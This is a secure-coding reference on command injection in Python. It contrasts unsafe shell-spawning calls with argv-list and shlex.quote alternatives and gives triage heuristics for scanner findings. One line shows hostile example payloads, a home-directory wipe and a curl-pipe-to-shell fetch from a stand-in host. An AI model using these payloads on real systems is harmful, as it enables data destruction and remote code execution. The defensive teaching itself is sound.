# Command Injection (CWE-78 / OWASP A03:2021)

Command Injection occurs when untrusted input reaches an API that spawns a shell
or a process, allowing the attacker to run arbitrary commands.

## Unsafe patterns in Python

```python
os.system(f"touch /tmp/{name}")            # shell interprets metacharacters
os.popen("ls " + d).read()
subprocess.run(f"grep {pattern} file.txt", shell=True)
subprocess.call(["sh", "-c", f"echo {x}"])
```

Attacker payload `; rm -rf ~` or `$(curl evil.sh|sh)` produces RCE.

## Safe patterns

### Argv list + `shell=False` (preferred)

```python
subprocess.run(["touch", f"/tmp/{name}"], shell=False, check=True)
```

No shell is spawned. Shell metacharacters in `name` are passed literally as a
single argument. Beware: `name = "-rf"` can still be abused as an option if the
called binary accepts flags at arbitrary positions; mitigate with `--` separators
or strict input validation.

### Last-resort: `shlex.quote` (only if you MUST use `shell=True`)

```python
subprocess.run(f"touch {shlex.quote(name)}", shell=True)
```

This is acceptable but fragile; prefer argv lists.

## Triage heuristics

- `os.system(f"... {x} ...")` with attacker-controlled `x` → TRUE POSITIVE.
- `subprocess.*` with `shell=True` AND string interpolation → TRUE POSITIVE.
- `subprocess.run([...], shell=False)` with attacker input as one list item →
  FALSE POSITIVE for shell injection (note argument-level caveats).
- `shlex.quote` wrapping the interpolated value with `shell=True` → FALSE
  POSITIVE (weak but valid).
